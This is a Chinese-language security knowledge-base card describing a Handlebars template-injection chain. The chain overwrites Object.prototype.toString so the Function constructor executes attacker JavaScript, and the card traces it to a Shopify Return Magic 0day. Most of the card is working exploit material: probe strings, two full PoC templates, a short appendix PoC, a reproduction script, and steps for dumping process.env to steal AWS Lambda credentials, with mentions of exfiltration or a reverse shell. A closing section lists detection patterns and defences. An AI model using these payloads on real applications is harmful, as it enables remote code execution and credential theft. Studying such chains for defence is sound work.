---
id: web-nodejs-ssti-handlebars-tostring-overwrite-function-constructor-rce
title: Handlebars 模板注入 RCE：重写 Object.prototype.toString，让编译器追加的作用域对象参数变成 Function 构造器的函数体
type: scenario
domain: web
path: web/nodejs/ssti
technique: handlebars-tostring-overwrite-function-constructor-rce
tags:
- nodejs
- handlebars
- ssti
- template-injection
- function-constructor
- prototype
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1337
  verified_at: '2026-12-16T23:34:18+08:00'
  notes: '已对照原文全文与 3 张截图核对：{{this}}→[object Object]、lambda 辅助代码、编译器追加模板作用域对象致 SyntaxError: Function arg string contains parenthesis（图01）、变体一 getOwnPropertyDescriptor/defineProperty 覆盖 toString 的 test.js+example.html、变体二 bind.apply+Array+getOwnPropertyDescriptor(...,0) 最终 PoC、附录短 PoC、图02 本地 process.env 回显、图03 AWS Lambda 环境变量（alveo-iapi-merchants / AWS_Lambda_nodejs6.10 / us-east-1）均与原文一致；advisory 755 为原文所述；dedup 判 likely_duplicate 的 4.1.2 __lookupGetter__ 绕过卡为不同版本/不同绕过原语，非同链；未独立复现。'
url: /docs/web/nodejs/ssti/web-nodejs-ssti-handlebars-tostring-overwrite-function-constructor-rce/
draft: false
kb_aliases:
- Handlebars 模板注入 RCE
- Handlebars toString 重写逃逸
- defineProperty Object.prototype toString Function
- Handlebars with helper Function constructor
- blockHelperMissing bind toString
- handlebars 模板注入 0day
---

## 一句话结论

Handlebars 把模板编译成 JS 函数执行，模板内可经 `this.constructor.constructor` 拿到 Function 构造器，但编译器调用模板里的任何函数时都会把模板作用域对象（`this`，按 `Object.toString()` 变成 `[object Object]`）追加为最后一个参数，`Function("test","test", this)` 得到函数体 `[object Object]` 而报 SyntaxError；用 `{{#with ...}}` 配合 `Object.defineProperty(Object.prototype, "toString", <descriptor>)` 把 `Object.prototype.toString` 覆盖为返回攻击者可控字符串的函数（descriptor 来自 `getOwnPropertyDescriptor`，或用 `bind` 构造绑定函数再取数组元素描述符），追加参数便 stringify 成 payload 函数体，`{{#with (obj.constructor.constructor "test")}}` 即执行任意 JS / 进程级 RCE（Shopify Return Magic 邮件模板上的 0day，随后 npm advisory 755 发布禁止访问构造函数的补丁）。

## 原理

- **SSTI 识别**：用户可控的模板变量（如邮件模板里的 `{{order.number}}`、`{{email}}`）被服务端编译渲染；注入 `{{this}}`、`{{self}}` 后渲染出 `[object Object]`，说明模板引擎把当前上下文对象求值输出——与 Handlebars 行为一致（Mustache 同样用 `{{}}` 但 logicless，且 `{{this}}` 的结果不同）。进一步可访问 `{{this.__proto__}}`、`{{this.constructor.constructor}}` 等对象属性与构造函数。
- **直接调构造函数为何失败**：`{{this.constructor.constructor "console.log(process.pid)"}}` 只回显字符串而不执行。原文引用 Handlebars `runtime.js` 的 lambda 辅助：
  ```js
  lambda: function(current, context) {
    return typeof current === 'function' ? current.call(context) : current;
  }
  ```
  值为函数时会以模板作用域 `context` 调用 `current.call(context)`，参数语义被改写成 owner/context，而不是按预期把字符串当函数体传给 `Function`。
- **with helper 的作用与局限**：`{{#with "JS字符串"}}...{{/with}}` 可把当前上下文切换成指定值；但 `function.call(owner, ...)` 的第一个参数是 owner 对象，`with` 单独不足以让 `Function` 以 payload 为函数体。
- **核心障碍——编译器追加模板作用域对象**：模板内调用任何函数时，编译器都会把模板作用域的 `Object` 追加为最后一个参数。例如模板里写 `constructor.constructor("test","test")`，实际变成 `constructor.constructor("test", "test", this)`；这个 `this` 经类似 `Object.toString()` 的转换变成 `[object Object]`，相当于生成：
  ```js
  function anonymous(test, test) {
  [object Object]
  }
  ```
  结果 SyntaxError（原文另一条 Array.map 路线即因此报 `SyntaxError: Function arg string contains parenthesis`）。
- **绕过—重写 toString**：既然追加参数会被字符串化，就用 `Object.defineProperty(Object.prototype, "toString", descriptor)` 把 `Object.prototype.toString` 改成一个返回攻击者可控字符串的函数；这样 `Function("test", this)` 中追加的 `this` 字符串化后就是 payload，成为函数体被执行。模板内不能自定义函数，所以 descriptor 需要从别处取：
  - **变体一（作用域内有返回用户输入的函数）**：`getOwnPropertyDescriptor(this, "getStoreName")` 返回 `{value: getStoreName, ...}` 的描述符对象，原样传给 `defineProperty(Object.prototype, "toString", descriptor)` 即把 `toString` 换成 `getStoreName`（其返回值 `storeName` 是用户可控字符串）；随后 `constructor.constructor "test"` 触发。
  - **变体二（无需作用域自定义函数，bind 构造）**：`x=''` 时 `x.constructor` 为 String，`x.constructor.bind.apply(x.constructor, [x.constructor.bind, payload])` 造出一个「调用即返回 payload 字符串」的绑定函数（payload 作为 bind 预置参数传给 String）；`Array(myToString)` 后 `Object.getOwnPropertyDescriptor(arr, 0)` 取到元素描述符，写到 `Object.prototype.toString`，再 `Object.constructor("test", this)()` 让 Function 以被覆盖的 toString 结果作为函数体。
- **实际影响**：在 Shopify Return Magic 的 Email Workflow 模板注入后，用 `return JSON.stringify(process.env);` 作为函数体，回显了 AWS Lambda 环境变量（`AWS_LAMBDA_FUNCTION_NAME=alveo-iapi-merchants`、`AWS_EXECUTION_ENV=AWS_Lambda_nodejs6.10`、`AWS_REGION`、`AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN` 等），证明模板注入可升级为进程内任意 JS 与该环境下的凭据泄露/接管。
- **修复**：向 npm 安全团队报告后，Handlebars 发布禁止访问构造函数的补丁（npm advisory 755）；此后出现的绕过（`__lookupGetter__`/`propertyIsEnumerable` 等）见关联卡。

## 触发条件

- 应用把用户可控输入作为 Handlebars 模板字符串编译/渲染（`handlebars.compile(userInput)`，如可自定义的邮件/通知模板），未做模板白名单或预编译隔离。
- 模板上下文是普通 JS 对象（`this` 可访问 `constructor` 链），Node.js 环境（RCE 需 `process`/`require`；仅任意 JS 时浏览器环境亦可）。
- 目标 Handlebars 为修补前版本（原文未给出具体版本号，只说明报告后发布了禁止访问构造函数的补丁；advisory 755 之后需改用绕过手法）。
- 变体一要求模板作用域里存在返回用户可控字符串的函数；变体二不需要，但语法更复杂。

## 利用步骤

1. 在疑似模板注入点提交 `{{this}}` / `{{self}}`，返回 `[object Object]` 说明是 Handlebars 风格模板求值，且模板可访问上下文对象；再试 `{{this.constructor.constructor}}` 确认构造函数链可达。
2. 试 `{{this.constructor.constructor "console.log(process.pid)"}}`：只回显字符串不执行，属正常（lambda 语义），不要据此放弃。
3. 选一条 toString 覆盖路线：
   - 作用域里有返回用户输入的函数（如 `getStoreName`）→ 用 `{{#with this as |test|}}` 内嵌 `test.constructor.getOwnPropertyDescriptor this "getStoreName"` → `test.constructor.defineProperty test.constructor.prototype "toString" this` → `test.constructor.constructor "test"`；
   - 没有可用函数 → 用 `bind.apply` 构造绑定函数 + `Array(...)` + `getOwnPropertyDescriptor(..., 0)` 取描述符覆盖 `Object.prototype.toString`，再 `obj.constructor.constructor "test"`。
4. `{{#with (…constructor "test")}}` 触发 Function 构造执行函数体；payload 用 `return JSON.stringify(process.env);` 回显验证，或替换为命令执行/外带。
5. 无回显时把结果写文件、DNS/HTTP 外带或直接反弹 shell；注意目标可能运行在 Lambda 等无 shell 环境时优先 `process.env` / `require` 取信息。
6. 确认漏洞后，若目标 Handlebars 已含 advisory 755 补丁（4.1.2），改用关联卡的 `__lookupGetter__` 绕过链。

## PoC

探测：

```handlebars
{{this}}
{{self}}
{{this.constructor.constructor}}
```

变体一（作用域有返回用户输入的函数）— 本地复现（原文 test.js + example.html）：

```js
// test.js
var handlebars = require('handlebars'),
  fs = require('fs');
var storeName = "console.log(process.pid)" // this should be a user-controlled string
function getStoreName(){
  return storeName;
}
var scope = {
  getStoreName: getStoreName
}
fs.readFile('example.html', 'utf-8', function(error, source){
  var template = handlebars.compile(source);
  var html = template(data);
  console.log(html)
});
```

```handlebars
{{! example.html }}
{{#with this as |test|}}
  {{#with (test.constructor.getOwnPropertyDescriptor this "getStoreName")}}
    {{#with (test.constructor.defineProperty test.constructor.prototype "toString" this)}}
      {{#with (test.constructor.constructor "test")}} {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

运行输出 `1337`（`console.log(process.pid)` 被执行）。

变体二（无作用域自定义函数，bind 构造）— 最终 PoC 模板：

```handlebars
{{#with this as |obj|}}
    {{#with (obj.constructor.keys "1") as |arr|}}
        {{arr.pop}}
        {{arr.push obj.constructor.name.constructor.bind}}
        {{arr.pop}}
        {{arr.push "return JSON.stringify(process.env);"}}
        {{arr.pop}}
            {{#blockHelperMissing obj.constructor.name.constructor.bind}}
              {{#with (arr.constructor (obj.constructor.name.constructor.bind.apply obj.constructor.name.constructor arr))}}
                {{#with (obj.constructor.getOwnPropertyDescriptor this 0)}}
                  {{#with (obj.constructor.defineProperty obj.constructor.prototype "toString" this)}}
                     {{#with (obj.constructor.constructor "test")}}
                        {{this}}
                     {{/with}}
                  {{/with}}
                {{/with}}
              {{/with}}
            {{/blockHelperMissing}}
  {{/with}}
{{/with}}
```

等价的 JS 逻辑（原文注释）：

```js
x = ''
myToString = x.constructor.bind.apply(x.constructor, [x.constructor.bind,"console.log(process.pid)"])
myToStringArr = Array(myToString)
myToStringDescriptor = Object.getOwnPropertyDescriptor(myToStringArr, 0)
Object.defineProperty(Object.prototype, "toString", myToStringDescriptor)
Object.constructor("test", this)()
```

另一份更短 PoC（原文附录，未附逐句解释）：

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return JSON.stringify(process.env);"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

原文在真实目标（邮件模板功能）注入后回显 AWS Lambda 环境变量：`AWS_LAMBDA_FUNCTION_NAME=alveo-iapi-merchants`、`AWS_EXECUTION_ENV=AWS_Lambda_nodejs6.10`、`AWS_REGION=us-east-1`、`AWS_LAMBDA_LOG_GROUP_NAME=/aws/lambda/alveo-iapi-merchants`，以及被涂红的 `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` / `AWS_SESSION_TOKEN`。

## 变体与关联

- 同源后续（修补后绕过）：[[web-nodejs-ssti-handlebars-with-lookupgetter-function-constructor-escape]]（Handlebars 4.1.2，针对 npm advisory 755 补丁用 `__defineGetter__`/`__lookupGetter__` 绕 `propertyIsEnumerable` 限制再取 Function）；本卡是其修补前的原版 0day 链，机制为「重写 Object.prototype.toString 让追加参数变成函数体」，二者为同一引擎不同版本/不同绕过点，不重复。
- 关联：[[web-nodejs-ssti-handlebars-ast-injection]]（Handlebars.compile 接受 AST 对象导致字面量拼接注入，不同面）、[[web-nodejs-ssti-sqlpad-cve-2022-0944-connection-test-rce]]（Handlebars 注入落到命令执行的另一入口）、[[web-nodejs-ssti-nunjucks-sandbox-escape-constructor-childprocess]]、[[web-nodejs-ssti-pug-template-upload-function-constructor-rce]]（同类 constructor→Function 逃逸）、[[web-generic-ssti-engine-identification-decision-tree-errors]]（引擎识别）。
- 原文记录的失败路线：`{{#with "payload"}}{{#this.constructor.constructor}}{{#this}}{{/this}}...`（`function.call(owner, ...)` 参数语义不符）；`{{#with 1 as |int|}}{{#blockHelperMissing int as |array|}}{{#with (array.constructor "console.log(process.pid)")}}{{this.pop}}{{array.map this.constructor.constructor array}}...`（报 `SyntaxError: Function arg string contains parenthesis`）。这些路线因“编译器总追加一个参数”而失败。
- 边界：模板输入被白名单/预编译固定、Handlebars 已打 advisory 755 及后续修复、在 isolated-vm 等隔离环境渲染、或 `constructor`/`getOwnPropertyDescriptor`/`defineProperty` 被过滤时，本链失效；变体一依赖作用域内存在返回用户可控字符串的函数，变体二只需要 `Object`/`String`/`Array` 等内置对象。

## 检测与防御

- 检测：模板输入/渲染内容检查 `{{#with`、`constructor.constructor`、`getOwnPropertyDescriptor`、`defineProperty`、`Object.prototype`、`toString`、`blockHelperMissing`、`lookup`、`string.sub`、`string.split` 等组合特征；异常探测（`{{this}}` 回显 `[object Object]`）；渲染结果中出现环境变量、函数源码或 `SyntaxError: Function arg string contains parenthesis` 等报错日志。
- 防御：不要把用户输入当模板编译——模板使用固定白名单/预编译模板，运行期只传 context；升级 Handlebars 到含 advisory 755 修复的版本并继续跟进后续绕过修复；在 isolated-vm/vm2 等隔离环境渲染不可信模板；过滤模板里的 `constructor`/`__proto__`/`defineProperty` 等属性访问；Node 进程/Lambda 用最小权限 IAM，避免环境变量中放置长期凭据。
